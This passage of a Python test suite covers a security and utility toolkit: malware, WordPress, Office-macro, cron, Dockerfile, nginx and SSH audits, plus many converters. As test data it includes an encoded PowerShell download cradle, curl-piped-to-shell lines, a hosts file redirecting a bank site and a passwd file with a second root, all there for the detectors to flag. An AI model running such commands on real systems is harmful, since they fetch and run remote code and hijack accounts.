    wp = json.dumps({"version": {"number": "6.4.1", "status": "outdated", "vulnerabilities": [{"title": "WP < 6.4.2 - RCE"}]},
                     "main_theme": {"slug": "astra", "version": {"number": "4.0"}},
                     "plugins": {"akismet": {"version": {"number": "5.0"}, "outdated": True, "vulnerabilities": []}},
                     "interesting_findings": [{"type": "readme", "to_s": "readme.html"}]})
    keys = "pub:u:255:22:4EB7F1FA241ECE03:1795970000:::u:::scSC::::::ed25519:::0:\nfpr:::::::::0C46C35A70ACFE5B9B1AD5E64EB7F1FA241ECE03:\nuid:u::::1795970000::X::ego test <t@example.com>::::::::::0:\n"
    outputs = {"clamscan": clam, "wpscan": wp, "gpg": keys}
    monkeypatch.setattr(security, "call", lambda name, args, **kw: outputs[name])
    monkeypatch.setattr(media, "call", lambda name, args, **kw: outputs[name])
    assert "1 infected" in go("clamav", target=str(tmp_path)) and "EICAR" in go("clamav", target=str(tmp_path))
    out = go("wordpress", url="example.com", allowed="yes")
    assert "6.4.1 (outdated)" in out and "akismet" in out and "RCE" in out and "readme.html" in out
    key = tmp_path / "k.asc"
    key.write_text("-----BEGIN PGP PUBLIC KEY BLOCK-----")
    out = go("pgp-key", path=str(key))
    assert "EdDSA" in out and "ego test" in out and "0C46C35A" in out


@pytest.mark.skipif(__import__("shutil").which("ffmpeg") is None, reason="needs ffmpeg")
def test_loudness(tmp_path):
    import subprocess

    wav = tmp_path / "a.wav"
    subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", "sine=f=440:d=2", str(wav)], check=True)
    out = go("loudness", path=str(wav), silence="-50 dB")
    assert "LUFS" in out and "vs Spotify" in out


def test_network_and_domain_0_20(monkeypatch):
    out = go("ipv6", address="fe80::21a:2bff:fe3c:4d5e")
    assert "00:1a:2b:3c:4d:5e" in out and "link-local" in out
    assert "192.0.2.4" in go("ipv6", address="2002:c000:204::1")
    with pytest.raises(ToolError):
        go("ipv6", address="10.0.0.1")
    with pytest.raises(ToolError, match="private"):
        go("blocklists", target="192.168.1.1")
    from ego.tools import domain

    typos = domain._typos("example", "com")
    assert {"exmple.com", "exampel.com", "examp1e.com", "example.net", "example-login.com"} <= typos and "example.com" not in typos

    class Ans(list):
        pass

    class Target:
        target = type("T", (), {"to_text": lambda self: "gone.herokuapp.com."})()

    import dns.resolver

    def resolve(self, name, rtype):
        if rtype == "CNAME":
            return [Target()]
        raise dns.resolver.NXDOMAIN

    monkeypatch.setattr(domain, "_ct_names", lambda d: {"shop.example.com": "2024-01-01"})
    monkeypatch.setattr(dns.resolver.Resolver, "resolve", resolve)
    out = go("takeover", domain="example.com", extra="")
    assert "DANGLING" in out and "herokuapp.com" in out and "1 at risk" in out


def test_files_and_scripts_0_20(tmp_path):
    import base64
    import gzip
    import zipfile

    doc = tmp_path / "x.docm"
    with zipfile.ZipFile(doc, "w") as z:
        z.writestr("docProps/core.xml", "<x><dc:creator>Alice</dc:creator></x>")
        z.writestr("word/document.xml", "<w:document/>")
        z.writestr("word/vbaProject.bin", b"..Document_Open..")
        z.writestr("word/_rels/settings.xml.rels", '<Relationship Type="http://x/attachedTemplate" Target="http://e.example/t" TargetMode="External"/>')
    out = go("office", path=str(doc))
    assert "Alice" in out and "macros that run on open" in out and "template injection" in out
    inner = base64.b64encode("IEX (iwr http://198.51.100.7/a)".encode("utf-16-le")).decode()
    outer = base64.b64encode(gzip.compress(f"powershell -enc {inner}".encode())).decode()
    out = go("deobfuscate", data=outer)
    assert "layer 2" in out and "198[.]51[.]100[.]7" in out and "IEX" in out
    assert go("deobfuscate", data="hello") == "Nothing encoded found"
    a = go("test-data", count="5", format="CSV", seed="1")
    assert a == go("test-data", count="5", format="CSV", seed="1") and a.count("\n") == 5 and "@example.com" in a
    with pytest.raises(ToolError):
        go("test-data", count="0", format="JSON", seed="")


def test_local_audits_0_21(tmp_path):
    from ego.tools.domain import _cookie_findings, _csp_findings
    from ego.tools.machine import _cron_jobs

    passwd = "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\nbob::1001:1001::/tmp:/bin/zsh\ndaemon:x:2:2::/:/usr/bin/nologin\n"
    out = go("accounts", data=passwd)
    assert "3 accounts can log in, 2 worth a look" in out and "a second root" in out and "NO PASSWORD" in out and "daemon" not in out
    hosts = "127.0.0.1 localhost\n0.0.0.0 ads.example\n203.0.113.9 www.paypal.com\n192.168.1.5 nas\n"
    out = go("hosts-file", data=hosts)
    assert "1 names blocked" in out and "REDIRECTS A WELL-KNOWN SITE" in out and "nas" in out
    if os.name != "nt":
        (tmp_path / "open").mkdir()
        (tmp_path / "open").chmod(0o777)
        (tmp_path / "run.sh").write_text("x")
        (tmp_path / "run.sh").chmod(0o777)
        (tmp_path / "commons").mkdir()
        (tmp_path / "commons").chmod(0o1777)
        out = go("world-writable", folder=str(tmp_path))
        assert "2 world-writable entries" in out and "STICKY" in out and "EXECUTABLE" in out and "commons" not in out
    jobs = _cron_jobs("SHELL=/bin/sh\n*/5 * * * * root curl -s http://x/a | sh\n@daily root /usr/bin/backup\n", "crontab", True)
    assert [j[1] for j in jobs] == ["root", "root"] and jobs[0][4] == "downloads and runs code" and jobs[1][4] == ""
    f = {d: r for r, d, _ in _csp_findings("default-src 'self'; script-src 'self' 'unsafe-inline' https:")}
    assert f["script-src"] == "HIGH" and f["object-src"] == "medium" and "base-uri" in f
    assert _cookie_findings("sid=1; Path=/; Secure; HttpOnly; SameSite=Lax", True) == ("sid", "ok")
    assert "no HttpOnly" in _cookie_findings("t=1; SameSite=None", True)[1]
    out = go("csp", target="Content-Security-Policy: script-src 'nonce-a' 'strict-dynamic'; object-src 'none'; base-uri 'none'\nSet-Cookie: a=b")
    assert "CSP: 2 findings" in out and "1 of 1 missing flags" in out


def test_tools_0_22(tmp_path):
    import subprocess

    from ego.tools.encoding import b58decode, b58encode
    from ego.tools.security import kernel_trust

    assert b58decode(b58encode(b"\0\0hello")) == b"\0\0hello"
    out = go("base58", data="1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", mode="decode")
    assert "valid checksum" in out and "P2PKH" in out
    assert "as text" in go("base58", data=go("base58", data="hi there", mode="encode"), mode="decode")
    with pytest.raises(ToolError):
        go("base58", data="0OIl", mode="decode")
    out = go("semver", versions="1.10.0 1.2.0 2.0.0-rc.1 2.0.0 v1.9.3", range="^1.2")
    assert out.index("1.9.3") < out.index("1.10.0") < out.index("2.0.0-rc.1") and "Newest in ^1.2: 1.10.0" in out and "3.0.0" in out
    assert "Newest in ~1.9: v1.9.3" in go("semver", versions="1.9.0 v1.9.3 1.10.0", range="~1.9")
    assert "Newest in >=1 <2: 1.10.0" in go("semver", versions="0.9 1.10.0 2.0.0", range=">=1 <2")
    with pytest.raises(ToolError):
        go("semver", versions="banana", range="")
    out = go("slug", data="Őszi Fesztivál & Bál — 2026!", max="60")
    assert "oszi-fesztival-and-bal-2026" in out and "OSZI_FESZTIVAL_AND_BAL_2026" in out
    assert "a-b" in go("slug", data="a b ccccccccc", max="8")
    sysroot = tmp_path / "sys"
    (sysroot / "sys/kernel/security").mkdir(parents=True)
    (sysroot / "sys/kernel/security/lockdown").write_text("[none] integrity confidentiality\n")
    (sysroot / "proc/sys/kernel").mkdir(parents=True)
    (sysroot / "proc/sys/kernel/tainted").write_text("12289\n")
    (sysroot / "sys/module/nvidia").mkdir(parents=True)
    (sysroot / "sys/module/nvidia/taint").write_text("POE\n")
    if os.name != "nt":
        out = kernel_trust(str(sysroot))
        assert "legacy BIOS" in out and "UNSIGNED module loaded" in out and "proprietary" in out and "nvidia" in out
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    (repo / ".gitignore").write_text("*.log\n")
    (repo / "app.log").write_text("x")
    (repo / ".env").write_text("TOKEN=x")
    out = go("gitignore", folder=str(repo), path="app.log")
    assert "app.log is IGNORED by *.log" in out and "Add these to .gitignore" in out and ".env" in out


def test_tools_0_23(tmp_path):
    from ego.tools.network import _dns_owner, _resolver_rows
    from ego.tools.security import _unit_scores

    neigh = "192.168.1.1 dev wlan0 lladdr aa:bb:cc:00:00:01 REACHABLE\n192.168.1.50 dev wlan0 lladdr aa:bb:cc:00:00:01 STALE\n192.168.1.7 dev wlan0 lladdr 11:22:33:44:55:66 STALE\n"
    out = go("arp-check", data=neigh)
    assert "3 addresses, 2 devices" in out and "192.168.1.1, 192.168.1.50" in out and "IP conflict" in out
    win = "  192.168.0.1          00-11-22-33-44-55     dynamic\n  192.168.0.9          66-77-88-99-aa-bb     dynamic\n"
    assert "no sign of ARP spoofing" in go("arp-check", data=win)
    srv, rows = _resolver_rows("nameserver 127.0.0.53\n", "Global\n  Protocols: +LLMNR -mDNS +DNSOverTLS DNSSEC=no/unsupported\n"
                               "Current DNS Server: 1.1.1.1#cloudflare-dns.com\n       DNS Servers: 1.1.1.1#cloudflare-dns.com 9.9.9.9\n")
    assert srv[0] == ("1.1.1.1", "Cloudflare", "cloudflare-dns.com") and srv[1][1] == "Quad9" and ("encrypted (DNS over TLS)", "yes") in rows
    assert _resolver_rows("nameserver 192.168.1.2\n", "")[0] == [("192.168.1.2", "your network (router, Pi-hole...)", "")]
    assert _dns_owner("100.84.1.2").startswith("Tailscale") and _dns_owner("2606:4700:4700::1001") == "Cloudflare"
    out = go("protobuf", data="0a0b48656c6c6f20776f726c641096011a0408011002")
    assert '1: "Hello world"' in out and "2: 150" in out and "3 {" in out
    assert go("protobuf", data="CgtIZWxsbyB3b3JsZBCWARoECAEQAg==") == out
    with pytest.raises(ToolError):
        go("protobuf", data="ffff")
    raw = "UNIT                 EXPOSURE PREDICATE HAPPY\nsshd.service              9.6 UNSAFE    😨\ncups.service              4.2 OK        🙂\n"
    assert _unit_scores(raw) == [("sshd.service", 9.6, "UNSAFE"), ("cups.service", 4.2, "OK")]
    ics = tmp_path / "c.ics"
    ics.write_bytes(("BEGIN:VCALENDAR\r\nX-WR-CALNAME:School\r\nBEGIN:VEVENT\r\nSUMMARY:Exam\\, maths\r\nDTSTART;TZID=Europe/Budapest:20991203T080000\r\n"
                   "LOCATION:Room\r\n  12\r\nBEGIN:VALARM\r\nEND:VALARM\r\nEND:VEVENT\r\nBEGIN:VEVENT\r\nSUMMARY:Weekly\r\nDTSTART:20200901T090000Z\r\n"
                   "RRULE:FREQ=WEEKLY\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n").encode())
    out = go("calendar", path=str(ics))
    assert "School: 2 events, 1 still ahead" in out and "Exam, maths" in out and "Room 12" in out and "reminder" in out and "repeats weekly" in out
    assert out.index("Weekly") < out.index("Exam")
    with pytest.raises(ToolError):
        (tmp_path / "x.ics").write_text("hello")
        go("calendar", path=str(tmp_path / "x.ics"))


def test_tools_0_24(tmp_path):
    out = go("checksum", data="123456789", mode="text")
    for v in ("0xCBF43926", "0x29B1", "0x4B37", "0xE3069283", "0xF4", "0x091E01DE"):
        assert v in out
    assert "0xC8F0" in go("checksum", data="61 62 63 64 65", mode="hex")
    with pytest.raises(ToolError):
        go("checksum", data="zz", mode="hex")
    out = go("units", data="5 km")
    assert "length" in out and "3.106856" in out and "5 000" in out
    assert "22.222222" in go("units", data="72 °F") and "1.013" in go("units", data="1013 hPa")
    for bad in ("5 parsecs", "-300 C", "km"):
        with pytest.raises(ToolError):
            go("units", data=bad)
    out = go("word-frequency", data="The cat and the cat and a dog. Dog!", top="5", filler="skip")
    assert "cat" in out and "50.0%" in out and "the " not in out.split("\n\n")[1]
    assert "the" in go("word-frequency", data="the the cat", top="5", filler="keep").split("\n\n")[1]
    macs = go("mac-address", count="20", prefix="", kind="unicast").split("\n\n")[1].splitlines()[2:]
    assert len(macs) == 20 and all(int(m.split()[0][:2], 16) & 3 == 2 for m in macs)
    assert all(m.startswith("00:1a:2b") for m in go("mac-address", count="3", prefix="00-1A-2B", kind="unicast").split("\n\n")[1].splitlines()[2:])
    with pytest.raises(ToolError):
        go("mac-address", count="1", prefix="abc", kind="unicast")
    f = tmp_path / "s.sh"
    f.write_bytes(b"#!/bin/sh\r\n\techo a \r\n  echo b\r\n")
    out = go("line-endings", path=str(f))
    assert "CRLF (Windows)" in out and "bad interpreter" in out and "tabs and spaces" in out and "first: 2" in out
    f.write_bytes(b"\xef\xbb\xbfa\nb\r\nc")
    out = go("line-endings", path=str(f))
    assert "mixed line endings" in out and "UTF-8 BOM" in out and "no newline at the end" in out


def test_tools_0_25(tmp_path):
    out = go("readability", data="The cat sat on the mat. The dog ran to the park. We all had fun in the sun.")
    assert "easy" in out and "sentences                  3" in out
    with pytest.raises(ToolError):
        go("readability", data="Too short.")
    out = go("bitwise", a="0b1010", b="0x0f", width="8")
    assert "0000 0101" in out and "0xF5" in out and "bit 1, 3" in out
    assert "signed 16-bit: -1" in go("bitwise", a="-1", b="", width="16")
    for bad in ("banana", "256"):
        with pytest.raises(ToolError):
            go("bitwise", a=bad, b="", width="8")
    assert '"b": [' in go("cbor", data="a26161016162820203")
    assert "tag 1 (epoch)" in go("cbor", data="wRpRS2ew")
    assert go("cbor", data="f93e00").startswith("1.5") and "18446744073709551616" in go("cbor", data="c249010000000000000000")
    assert '"streaming"' in go("cbor", data="7f657374726561646d696e67ff")
    assert "extra bytes" in go("cbor", data="0101")
    for bad in ("18", "zz", "9f01"):
        with pytest.raises(ToolError):
            go("cbor", data=bad)
    assert "2016-07-30 23:54:10.259 UTC" in go("sortable-id", count="1", ulid="01ARZ3NDEKTSV4RRFFQ69G5FAV")
    ids = [r.split()[0] for r in go("sortable-id", count="5", ulid="").splitlines()[2:]]
    assert len(ids) == 5 and ids == sorted(ids) and all(len(i) == 26 for i in ids)
    assert go("sortable-id", count="1", ulid=ids[0]).count("UTC") == 1
    with pytest.raises(ToolError):
        go("sortable-id", count="1", ulid="81ARZ3NDEKTSV4RRFFQ69G5FAV")
    (tmp_path / "docs").mkdir()
    (tmp_path / "docs/x.md").write_text("# Usage\n")
    (tmp_path / "README.md").write_text("# Intro\n\n## Set up `ego`\n\n[a](docs/x.md#usage) [b](docs/none.md) ![i](img.png) "
                                         "[c](#set-up-ego) [d](#nope) [w](https://x.y)\n\n```\n[e](skip.md)\n```\n")
    out = go("markdown-links", target=str(tmp_path))
    assert "2 Markdown files, 6 links" in out and "docs/none.md" in out and "missing image" in out and "#nope" in out
    assert "docs/x.md#usage" not in out and "#set-up-ego" not in out and "skip.md" not in out
    assert "No broken links" in go("markdown-links", target=str(tmp_path / "docs/x.md"))


def test_tools_0_26(tmp_path):
    from ego.tools.machine import mounts

    out = go("aspect-ratio", size="1920x1080", target="w=1280")
    assert "16:9, widescreen" in out and "1280x720" in out
    assert "64:27" in go("aspect-ratio", size="2560 x 1080", target="") and "portrait" in go("aspect-ratio", size="1080x1920", target="h=1280")
    assert "closest common" in go("aspect-ratio", size="1366x768", target="")
    for size_, tgt in (("0x5", ""), ("big", ""), ("4:3", "q=1")):
        with pytest.raises(ToolError):
            go("aspect-ratio", size=size_, target=tgt)
    out = go("ansi", data=r"\x1b[1;31mERROR\x1b[0m \e[38;2;255;128;0mo\e[0m ^[[?25l \x1b]0;title\x07end", mode="explain")
    assert "bold, red" in out and "#ff8000" in out and "cursor visible" in out and "window title: title" in out and "ERROR o  end" in out
    assert go("ansi", data="\x1b[32mok\x1b[0m", mode="strip") == "ok" and go("ansi", data="plain", mode="explain") == "No escape codes found"
    assert "never expose" in go("port-lookup", data="445") and "6379" in go("port-lookup", data="redis")
    assert "8080" in go("port-lookup", data="8000-8100") and "dynamic" in go("port-lookup", data="54321")
    for bad in ("0", "1-9000", "notaservicexyz"):
        with pytest.raises(ToolError):
            go("port-lookup", data=bad)
    info = b"d5:filesld6:lengthi100e4:pathl5:movie9:video.mkveed6:lengthi5e4:pathl9:setup.exeeee4:name4:pack12:piece lengthi16384e6:pieces20:" + b"x" * 20 + b"7:privatei1ee"
    t = tmp_path / "a.torrent"
    t.write_bytes(b"d8:announce14:udp://t.org:8013:announce-listll14:udp://t.org:80el13:http://b.org/ee4:info" + info + b"e")
    out = go("torrent", path=str(t))
    assert hashlib.sha1(info).hexdigest() in out and "movie/video.mkv" in out and "http://b.org/" in out and "runnable files" in out and "yes (no DHT" in out
    t.write_bytes(b"d3:foo3:bare")
    with pytest.raises(ToolError):
        go("torrent", path=str(t))
    t.write_bytes(b"d4:infod")
    with pytest.raises(ToolError):
        go("torrent", path=str(t))
    (tmp_path / "proc").mkdir()
    (tmp_path / "proc/mounts").write_text("/dev/sda2 / ext4 ro,relatime 0 0\nproc /proc proc rw 0 0\ntmpfs /tmp tmpfs rw,nosuid 0 0\n"
                                          "//pi/share /mnt/my\\040share cifs rw,relatime 0 0\n/dev/loop1 /snap/x squashfs ro 0 0\n")
    if os.name != "nt":
        out = mounts(str(tmp_path))
        assert "3 mounted" in out and "/mnt/my share" in out and "read-only" in out and "/tmp allows running" in out and "without nosuid" in out


def test_tools_0_27(tmp_path):
    wg = tmp_path / "wg0.conf"
    wg.write_bytes(b"[Interface]\nPrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\nAddress = 10.0.0.2/24\n\n[Peer]\nPublicKey = x\n"
                   b"Endpoint = vpn.example:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n\n[Peer]\nPublicKey = y\nAllowedIPs = 10.1.0.0/16\n\n"
                   b"[Peer]\nPublicKey = z\nAllowedIPs = 10.1.2.0/24, banana\n")
    out = go("wireguard", path=str(wg))
    assert "full tunnel" in out and "PersistentKeepalive" in out and "no DNS line" in out and "peers 2 and 3 both claim 10.1.2.0/24" in out
    assert "banana" in out and "yAnz5" not in out
    wg.write_text("[Peer]\nPublicKey = x\n")
    with pytest.raises(ToolError):
        go("wireguard", path=str(wg))
    cf = tmp_path / "compose.yml"
    cf.write_text("services:\n  web:\n    image: nginx\n    ports:\n      - \"8080:80\"\n      - \"127.0.0.1:9000:9000\"\n    environment:\n"
                  "      - DB_PASSWORD=hunter2\n      - API_TOKEN=${TOKEN}\n  agent:\n    image: portainer/agent:2.19.4\n    privileged: true\n"
                  "    network_mode: host\n    cap_add:\n      - NET_ADMIN\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock:ro\n      - /:/host\n")
    out = go("compose-audit", path=str(cf))
    assert "2 services, 8 findings" in out and "8080:80" in out and "9000" not in out and "API_TOKEN" not in out and "NET_ADMIN" in out
    assert out.index("privileged") < out.index("DB_PASSWORD") < out.index("nginx")
    cf.write_text("name: x\n")
    with pytest.raises(ToolError):
        go("compose-audit", path=str(cf))
    assert "1kΩ" in go("resistor", data="brown black red gold") and "±5%" in go("resistor", data="Brown, Black, Red, Gold")
    assert "47kΩ" in go("resistor", data="yellow violet orange") and "±20%" in go("resistor", data="yellow violet orange")
    out = go("resistor", data="4k7")
    assert "yellow violet red gold" in out and "yellow violet black brown brown" in out
    assert "4.7kΩ" in go("resistor", data="4500") and "4.3kΩ" in go("resistor", data="4.4k")
    for bad in ("pink black red", "abc", "0"):
        with pytest.raises(ToolError):
            go("resistor", data=bad)
    out = go("circuit", mode="LED resistor", a="5", b="2", c="20")
    assert "150Ω" in out and "1/4 W" in out
    assert "use                110Ω" in go("circuit", mode="LED resistor", a="3.3", b="2", c="12")
    out = go("circuit", mode="voltage divider", a="12", b="10k", c="3.3k")
    assert "2.977 V" in out and "ESP32" not in out
    assert "15.000 mA" in go("circuit", mode="Ohm's law", a="3.3", b="220", c="")
    with pytest.raises(ToolError):
        go("circuit", mode="LED resistor", a="2", b="3", c="10")
    sub = tmp_path / "gate.sub"
    sub.write_text("Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 315000000\nPreset: FuriHalSubGhzPresetOok650Async\nProtocol: Princeton\nBit: 24\nKey: 00 95 D5 D4\nTE: 400\n")
    out = go("flipper-signal", path=str(sub))
    assert "315.000 MHz" in out and "not allowed to transmit in the EU" in out and "Princeton" in out and "400 µs" in out
    sub.write_text("Filetype: Flipper SubGhz RAW File\nVersion: 1\nFrequency: 433920000\nPreset: FuriHalSubGhzPresetOok270Async\nProtocol: RAW\nRAW_Data: 500 -1000 200\nRAW_Data: -300\n")
    out = go("flipper-signal", path=str(sub))
    assert "pulses          4" in out and "200 µs" in out and "licence-free" in out
    ir = tmp_path / "tv.ir"
    ir.write_text("Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\naddress: 04 00 00 00\ncommand: 08 00 00 00\n"
                  "#\nname: Vol_up\ntype: raw\nfrequency: 38000\nduty_cycle: 0.33\ndata: 9000 4500 560\n")
    out = go("flipper-signal", path=str(ir))
    assert "buttons         2" in out and "NEC" in out and "38 kHz raw" in out
    (tmp_path / "x.rfid").write_text("Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 01 23 45 67 89\n")
    assert "EM4100" in go("flipper-signal", path=str(tmp_path / "x.rfid"))
    with pytest.raises(ToolError):
        go("flipper-signal", path=str(cf))
    (tmp_path / ".env").write_text("DB_HOST=localhost\nDB_PASSWORD=changeme\nSECRET_KEY=\nEXTRA=1\nEXTRA=2\nexport QUOTED=\"a b\"\n")
    (tmp_path / ".env.example").write_text("DB_HOST=localhost\nDB_PASSWORD=changeme\nSECRET_KEY=xxx\nREDIS_URL=redis://\nQUOTED=\n")
    out = go("env-compare", path=str(tmp_path / ".env"), example="")
    for s in ("REDIS_URL    missing", "EXTRA        only in .env", "SECRET_KEY   empty", "DB_PASSWORD  still the placeholder", "set twice"):
        assert s in out
    assert "localhost" not in out and "QUOTED" not in out
    with pytest.raises(ToolError):
        go("env-compare", path=str(sub), example="")
    out = go("commit-message", data="Added new feature.\nmore text\n---\nfeat(ui): add dark theme\n---\nwip\n---\nfeat!: drop py3.10\n---\nfeet: x")
    assert "1 of 5 messages fine" in out and "write it as a command" in out and "no blank line" in out and "says nothing" in out
    assert "BREAKING CHANGE" in out and "'feet' is not" in out


def test_tools_0_28(tmp_path):
    from ego.tools.files import base64 as b64

    entries = [{"time": 1200, "request": {"method": "GET", "url": "https://a.org/x?token=abc", "headers": [{"name": "Authorization", "value": "Bearer z"}]},
                "response": {"status": 200, "bodySize": 5000, "headers": [{"name": "Set-Cookie", "value": "s=1"}], "content": {"size": 9000}}},
               {"time": 30, "request": {"method": "POST", "url": "https://b.org/api"}, "response": {"status": 503, "bodySize": -1}},
               {"time": 5, "request": {"method": "GET", "url": "https://a.org/y"}, "response": {"status": 0}}]
    h = tmp_path / "x.har"
    h.write_text(json.dumps({"log": {"entries": entries}}))
    out = go("har", path=str(h))
    assert "3 requests to 2 hosts" in out and "1200 ms" in out and "2 failed" in out and "authorization header sent to a.org" in out
    assert "cookie set by a.org" in out and "URL parameter to a.org" in out and "Bearer z" not in out
    h.write_text('{"log": {}}')
    with pytest.raises(ToolError):
        go("har", path=str(h))
    js = tmp_path / "app.js"
    js.write_bytes(b"alert(1)")
    out = go("sri", path=str(js), algorithm="sha384")
    assert "sha384-" + b64.b64encode(hashlib.sha384(b"alert(1)").digest()).decode() in out and "<script" in out
    assert "<link" in go("sri", path=str(js.rename(tmp_path / "s.css")), algorithm="sha256")
    out = go("transfer-time", size="4.7 GB", speed="100 Mbit/s")
    assert "6 min 16 s" in out and "12.5 MB/s" in out and "NVMe" in out
    assert "time at full speed  1 h\n" in go("transfer-time", size="45 GB", speed="12.5MB/s") and "12.5 MB/s" in go("transfer-time", size="1 GB", speed="100")
    assert "8 s" in go("transfer-time", size="1GB", speed="1 Gbps")
    for s_, v in (("0 GB", "1"), ("big", "1"), ("1 GB", "fast")):
        with pytest.raises(ToolError):
            go("transfer-time", size=s_, speed=v)
    d = tmp_path / "Dockerfile"
    d.write_text("FROM python AS build\nFROM build\nENV DB_PASSWORD=hunter2\nARG API_KEY=$X\nRUN apt-get update\n"
                 "RUN apt-get install -y curl \\\n && curl -fsSL https://x.sh | bash\nADD https://e.com/a.tgz /a\nCOPY . /app\nEXPOSE 22 80\n")
    out = go("dockerfile-audit", path=str(d))
    assert "python has no fixed version" in out and "build has no" not in out and "DB_PASSWORD" in out and "API_KEY" not in out
    assert "pipes a download" in out and "line  level" in out and "\n6     high    pipes" in out and "no .dockerignore" in out and "runs as root" in out
    assert "exposes SSH" in out and "own RUN" in out and "no-install-recommends" in out and "ADD from a URL" in out
    (tmp_path / ".dockerignore").write_text(".git\n")
    d.write_text("FROM debian:12-slim\nCOPY . /app\nUSER app\nHEALTHCHECK CMD true\n")
    assert "nothing risky" in go("dockerfile-audit", path=str(d))
    key = tmp_path / "id_ed25519"
    key.write_text("k")
    key.chmod(0o644)
    cfg = (f"ForwardAgent yes\nHost pi\n  HostName 192.168.1.185\n  User botond\n  IdentityFile {key}\nHost lab\n"
           "  StrictHostKeyChecking no\n  UserKnownHostsFile /dev/null\n  Ciphers +aes128-cbc\n  ForwardX11Trusted yes\n")
    out = go("ssh-client", data=cfg)
    assert "2 host entries" in out and "192.168.1.185" in out and "(all)" in out and "host key check off" in out and "thrown away" in out
    assert "cbc" in out and "trusted X11" in out and ("can be read by other users" in out or os.name == "nt")
    assert "Nothing risky" in go("ssh-client", data="Host x\n  HostName x.org\n  StrictHostKeyChecking accept-new\n")


def test_tools_0_29(tmp_path):
    out = go("ip-range", data="10.0.0.5-10.0.0.20\n192.168.1.0/25\n192.168.1.128/25\n::1-::3")
    assert "10.0.0.8/29" in out and "192.168.1.0/24" in out and "IPv4: 6 blocks, 272 addresses" in out and "IPv6: 2 blocks" in out
    for bad in ("10.0.0.1-::1", "nope"):
        with pytest.raises(ToolError):
            go("ip-range", data=bad)
    conf = ("server {\n listen 443 ssl;\n ssl_certificate /c.pem;\n ssl_protocols TLSv1 TLSv1.2;\n ssl_ciphers HIGH:RC4;\n server_tokens on;\n"
            " location /static {\n  alias /var/www/static/;\n  autoindex on;\n }\n location /p/ { proxy_pass http://$host; }\n}\n")
    out = go("nginx-audit", data=conf)
    assert re.search(r"pasted:4 +high", out) and "RC4" in out and "off-by-slash" not in out and "reads the parent folder" in out and "autoindex" in out
    assert "Strict-Transport-Security" in out and "proxy_pass target" in out and "server_tokens on" in out and "dot files" in out
    safe = ("server_tokens off;\nadd_header Strict-Transport-Security x;\nadd_header X-Content-Type-Options nosniff;\nadd_header Content-Security-Policy x;\n"
            "add_header X-Frame-Options DENY;\nlocation ~ /\\. { deny all; }\nssl_protocols TLSv1.2 TLSv1.3;\nssl_ciphers HIGH:!RC4:!MD5;\n")
    assert "level" in go("nginx-audit", data=safe) and "high" not in go("nginx-audit", data=safe).split("\n", 2)[2]
    assert "one thousand two hundred thirty-fourth" in go("number-words", number="1234")
    assert "minus seven" in go("number-words", number="-7") and "three point two five" in go("number-words", number="3.25")
    assert "Twelve and 50/100" in go("number-words", number="12.5") and "twentieth" in go("number-words", number="20")
    assert "one million" in go("number-words", number="1,000,000")
    with pytest.raises(ToolError):
        go("number-words", number="12a")
    f = tmp_path / "a.svg"
    f.write_text("<svg onload=alert(1)></svg>")
    uri = go("data-uri", data=str(f)).split("\n\n")[1]
    assert uri.startswith("data:image/svg+xml;base64,")
    out = go("data-uri", data=uri)
    assert "image/svg+xml" in out and "27 bytes" in out and "carries scripts" in out
    assert "percent-encoded" in go("data-uri", data="data:,Hello%20World") and "Hello World" in go("data-uri", data="data:,Hello%20World")
    for bad in ("data:text/plain;base64,@@@", "data:nocomma", str(tmp_path / "none")):
        with pytest.raises(ToolError):
            go("data-uri", data=bad)
    (tmp_path / "Makefile").write_text(".PHONY: all\nall: build\nbuild:\n\tcc x.c\nX := 1\n")
    (tmp_path / "package.json").write_text('{"scripts": {"dev": "vite"}}')
    (tmp_path / "justfile").write_text("test:\n  pytest\nset shell := [\"bash\"]\n")
    (tmp_path / "Taskfile.yml").write_text("version: '3'\ntasks:\n  lint:\n    cmds: [x]\n  fmt:\n    cmds: [y]\n")
    (tmp_path / "pyproject.toml").write_text('[project.scripts]\ntool = "a:b"\n')
    (tmp_path / "run.sh").write_text("#!/bin/sh\n")
    out = go("project-tasks", folder=str(tmp_path))
    assert "make all" in out and "needs build" in out and "npm run dev" in out and "just test" in out and "task lint" in out and "task fmt" in out
    assert "tool  → a:b" in out and "./run.sh" in out and "X" not in out.split("\n")[0] and ".PHONY" not in out and "just set" not in out
    (tmp_path / "empty").mkdir()
    assert "No task files" in go("project-tasks", folder=str(tmp_path / "empty"))


def test_tools_0_30(tmp_path):
    import base64
    import shutil
    import struct

    out = go("percent", x="15", y="80")
    assert "12" in out and "18.75%" in out and "92" in out and "+433.333%" in out
    assert "is what %" not in go("percent", x="5", y="0") and "-50%" in go("percent", x="10", y="5")
    with pytest.raises(ToolError):
        go("percent", x="a", y="1")
    out = go("extract", data="see hxxps://evil[.]com/x.exe and a@b.org, 10.0.0.1 or fe80::1:2:3, mac 00:11:22:aa:bb:cc\n"
                             f"hash {'a' * 64} {'b' * 32} CVE-2021-44228 ping evil.com 999.1.1.1")
    assert "https://evil.com/x.exe" in out and "a@b.org" in out and "IPv4 (1)" in out and "fe80::1:2:3" in out and "00:11:22:aa:bb:cc" in out
    assert "SHA-256 (1)" in out and "MD5 (1)" in out and "cve-2021-44228" in out and "domain (1)" in out and "999.1.1.1" not in out
    assert go("extract", data="nothing here") == "Nothing found"

    def ssh_blob(kind, *fields):
        def s(b):
            return struct.pack(">I", len(b)) + b
        return base64.b64encode(s(kind.encode()) + b"".join(s(f) for f in fields)).decode()

    rsa = ssh_blob("ssh-rsa", b"\x01\x00\x01", b"\x00" + b"\xff" * 128)
    ed = ssh_blob("ssh-ed25519", b"k" * 32)
    ed2 = ssh_blob("ssh-ed25519", b"j" * 32)
